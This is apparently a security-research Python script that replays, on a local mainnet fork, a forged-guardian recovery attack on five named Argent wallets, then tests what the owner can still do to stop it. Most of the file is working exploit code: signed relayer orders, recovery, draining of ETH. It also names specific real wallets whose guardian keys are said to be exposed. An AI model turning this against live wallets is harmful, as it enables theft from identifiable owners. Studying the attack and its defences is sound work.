"""A forged guardian majority against five Argent wallets, and what the owner can still do.

Needs anvil and an archive node:
  ETH_RPC_URL=<node> uv run --with pycryptodome --with eth-abi --with eth-keys python3 run.py

On a local fork of block 26,588,000, test keys take the places of the guardians whose real keys are
exposed, of the wallet's owner and of the other guardians. Every order then carries real ECDSA
signatures and goes through the module's own relayer. Nothing is sent to mainnet.
"""
import json, os, subprocess, time, urllib.request
from Crypto.Hash import keccak
from eth_abi import decode, encode
from eth_keys import keys

PORT = 8756
URL = f"http://127.0.0.1:{PORT}"
MODULE = "0x9d58779365b067d5d3fcc6e92d237acd06f1e6a1"   # ArgentModule
STORE = "0x44da3a8051ba88eab0440db3779cab9d679ae76f"    # GuardianStorage
ZERO = "0x" + "00" * 20
RELAYER = "0x" + "a77ad".rjust(40, "0")
WALLETS = {  # wallet: its guardians that have sent a transaction (for a contract guardian, its owner)
    "0x0eef9ff29a845403dc29ed4501ccffe406a16728": ["0xaca1c3cd49f9579572b3917d1106cccfc37630b3", "0x3084fd3ee1355405b5c59d920288244c0554b186"],
    "0x15cbeb60385208b96a020ec51930aeac87c27ee9": ["0x29347d911d8bbc34e76e447b4bd930ac094da46f"],
    "0x584eaaabf2e13f5542b03548021a292b8f5da423": ["0x8831cf5235ffc41e0a7b7c2a4389576d8a06e7cd"],
    "0x7307adab9570df1eea17114f7122d1b33a8dade1": ["0x54d81ecdc6aa8663702862aa99ab0384446bf32c"],
    "0xa600c4778e32cadaadb82c8382443bbc769aef77": ["0x02716dc9c0b30b9c7349657069fb3d77e1f3def4"],
}


def h(b): return keccak.new(digest_bits=256, data=b).digest()
def key(name): return keys.PrivateKey(h(name.encode()))
def addr(k): return k.public_key.to_address()
def raw(x): return bytes.fromhex(x[2:])


def rpc(method, params):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    r = json.load(urllib.request.urlopen(urllib.request.Request(URL, body, {"content-type": "application/json"}), timeout=120))
    return r["result"] if "result" in r else {"error": r["error"]["message"]}


def call(sig, *args):
    """ABI-encode a call from its signature, e.g. call('lock(address)', w)."""
    inner, types, cur, depth = sig[sig.index("(") + 1:-1], [], "", 0
    for ch in inner:
        if ch == "," and depth == 0:
            types.append(cur); cur = ""; continue
        depth += (ch == "(") - (ch == ")"); cur += ch
    if cur: types.append(cur)
    return "0x" + h(sig.encode()).hex()[:8] + encode(types, list(args)).hex()


def view(to, sig, outs, *args):
    return decode(outs, raw(rpc("eth_call", [{"to": to, "data": call(sig, *args)}, "latest"])))


def why(frm, to, data):
    r = rpc("eth_call", [{"from": frm, "to": to, "data": data}, "latest"])
    return r["error"].replace("execution reverted: ", "") if isinstance(r, dict) else "?"


def send(frm, to, data):
    """Send from an account anvil impersonates; returns (receipt or None, reason)."""
    x = rpc("eth_sendTransaction", [{"from": frm, "to": to, "data": data, "gas": hex(5_000_000)}])
    if isinstance(x, dict): return None, x["error"].replace("execution reverted: ", "")
    while not (r := rpc("eth_getTransactionReceipt", [x])): time.sleep(.02)
    return (r, "") if r["status"] == "0x1" else (None, why(frm, to, data))


def relay(wallet, data, nonce, signers):
    """Send an order through the module's relayer with these signatures; says what happened."""
    d = raw(data)
    inner = h(b"\x19\x00" + raw(MODULE) + bytes(32) + d + (1).to_bytes(32, "big") + nonce.to_bytes(32, "big") + bytes(64) + bytes(40))
    digest = h(b"\x19Ethereum Signed Message:\n32" + inner)
    sigs = b""
    for k in signers:
        s = k.sign_msg_hash(digest); sigs += s.r.to_bytes(32, "big") + s.s.to_bytes(32, "big") + bytes([27 + s.v])
    r, reason = send(RELAYER, MODULE, call("execute(address,bytes,uint256,bytes,uint256,uint256,address,address)", wallet, d, nonce, sigs, 0, 0, ZERO, ZERO))
    if r is None: return f"refused ({reason})"
    done = next(l for l in r["logs"] if l["topics"][0] == "0x" + h(b"TransactionExecuted(address,bool,bytes,bytes32)").hex())
    return "runs" if int(done["topics"][2], 16) else f"refused ({why(MODULE, MODULE, data)})"


def ahead(hours): rpc("evm_increaseTime", [int(hours * 3600)]); rpc("evm_mine", [])
def owner(w): return view(w, "owner()", ["address"])[0]
def locked(w): return view(MODULE, "isLocked(address)", ["bool"], w)[0]
def finalize(w): return "runs" if send(RELAYER, MODULE, call("finalizeRecovery(address)", w))[0] else "refused"


def attack(w, exposed):
    own, thief = key("owner"), key("thief")
    guardians = list(view(STORE, "getGuardians(address)", ["address[]"], w)[0])
    honest = [g for g in guardians if g not in exposed]
    forged_keys = [key(f"forged{i}") for i in range(len(exposed))]
    honest_keys = [key(f"honest{i}") for i in range(len(honest))]
    for old, new in zip(exposed + honest, forged_keys + honest_keys):
        assert send(MODULE, STORE, call("revokeGuardian(address,address)", w, old))[0]
        assert send(MODULE, STORE, call("addGuardian(address,address)", w, addr(new)))[0]
    assert send(MODULE, w, call("setOwner(address)", addr(own)))[0]
    rpc("anvil_setBalance", [addr(own), hex(10**19)])
    forged = sorted(forged_keys, key=addr)
    recover = call("executeRecovery(address,address)", w, addr(thief))
    move = call("multiCall(address,(address,uint256,bytes)[])", w, [])
    cancel = call("cancelRecovery(address)", w)
    n = view(MODULE, "getNonce(address)", ["uint256"], w)[0] + 1
    need = lambda d: view(MODULE, "getRequiredSignatures(address,bytes)", ["uint256", "uint8"], w, raw(d))[0]
    print(f"\n## {w}: {len(guardians)} guardians, {len(exposed)} exposed, {need(recover)} needed to replace the owner")
    eth = lambda a: int(rpc("eth_getBalance", [a, "latest"]), 16)
    def pay(to): return call("multiCall(address,(address,uint256,bytes)[])", w, [(to, eth(w), b"")])
    safe, loot = "0x" + "5afe".rjust(40, "0"), addr(thief)
    print(f"it holds {eth(w) / 1e18:.4f} ETH")
    print("0. before an attack")
    first = rpc("evm_snapshot", [])
    print("  the owner sends all its ETH to a new address:", relay(w, pay(safe), n, [own]))
    print("  the owner adds the address to the trusted list:", "accepted" if send(addr(own), MODULE, call("addToWhitelist(address,address)", w, safe))[0] else "refused")
    ahead(35); print("  after 35 hours he sends:", relay(w, pay(safe), n + 1, [own]))
    ahead(2); print("  after 37 hours he sends:", relay(w, pay(safe), n + 2, [own]), f"- left: {eth(w)}, arrived: {eth(safe) / 1e18:.4f}")
    rpc("evm_revert", [first])
    print("  any order at all (an empty list):", relay(w, move, n, [own]))
    if len(forged) > 1: print("one forged guardian fewer starts a recovery:", relay(w, recover, 1, forged[:-1]))
    now = int(rpc("eth_getBlockByNumber", ["latest", False])["timestamp"], 16)
    print("the forged guardians start a recovery:", relay(w, recover, 1, forged))
    _, after, _ = view(MODULE, "getRecovery(address)", ["address", "uint64", "uint32"], w)
    print(f"  the wallet is locked: {locked(w)}, for {round((view(MODULE, 'getLock(address)', ['uint64'], w)[0] - now) / 3600)} hours; the new owner can be set after {round((after - now) / 3600)} hours")
    print("the owner's multiCall (an empty list):", relay(w, move, n + 1, [own]))
    print("the owner adds a trusted address:", send(addr(own), MODULE, call("addToWhitelist(address,address)", w, safe))[1] or "accepted")
    print("the owner cancels alone:", relay(w, cancel, 2, [own]), f"- a cancel needs {need(cancel)} signatures")
    for k in forged:
        r, _ = send(addr(own), MODULE, call("revokeGuardian(address,address)", w, addr(k)))
        print("the owner asks to revoke a forged guardian:", "accepted" if r else "refused", "- still a guardian:", view(MODULE, "isGuardian(address,address)", ["bool"], w, addr(k))[0])
    team = [own] + sorted(honest_keys[:need(cancel) - 1], key=addr)
    confirm = lambda: [send(RELAYER, MODULE, call("confirmGuardianRevokation(address,address)", w, addr(k))) for k in forged]
    start = rpc("evm_snapshot", [])

    print("A. nobody helps the owner")
    ahead(37); print("  after 37 hours the revocations are confirmed:", all(r for r, _ in confirm()))
    ahead(12); print("  after 49 hours anyone finishes the recovery:", finalize(w), "- the owner is the thief:", owner(w) == addr(thief))
    rpc("anvil_setBalance", [loot, hex(10**18)])
    assert send(loot, MODULE, call("addToWhitelist(address,address)", w, loot))[0]; spent = eth(loot)
    ahead(37); print("  he trusts his own address and, 37 hours later, sends himself all the ETH:", relay(w, pay(loot), n + 2, [thief]), f"- taken: {(eth(loot) - spent) / 1e18:.4f}, left: {eth(w)}")
    rpc("evm_revert", [start]); start = rpc("evm_snapshot", [])

    print(f"B. the owner and {len(team) - 1} honest guardian(s) cancel at once")
    print("  the cancel:", relay(w, cancel, 3, team), "- locked:", locked(w))
    print("  the forged guardians start again:", relay(w, recover, 4, forged), "- locked:", locked(w))
    rpc("evm_revert", [start]); start = rpc("evm_snapshot", [])

    print(f"C. the same, but after the revocations")
    ahead(35); print("  after 35 hours they can't be confirmed yet:", [e for _, e in confirm()])
    ahead(2); print("  after 37 hours they can:", all(r for r, _ in confirm()))
    print("  the cancel:", relay(w, cancel, 3, team), "- locked:", locked(w))
    print("  the forged guardians start again:", relay(w, recover, 4, forged))
    print("  the owner's multiCall (an empty list):", relay(w, move, n + 2, [own]))


node = subprocess.Popen([os.environ.get("ANVIL", "anvil"), "--fork-url", os.environ["ETH_RPC_URL"], "--fork-block-number", "26588000",
                         "--port", str(PORT), "--silent", "--no-rate-limit", "--auto-impersonate", "--timeout", "60000"])
try:
    for _ in range(100):
        try: rpc("eth_blockNumber", []); break
        except OSError: time.sleep(.3)
    for a in (RELAYER, MODULE): rpc("anvil_setBalance", [a, hex(10**19)])
    for w, exposed in WALLETS.items():
        snap = rpc("evm_snapshot", []); attack(w, exposed); rpc("evm_revert", [snap])
finally:
    node.terminate()
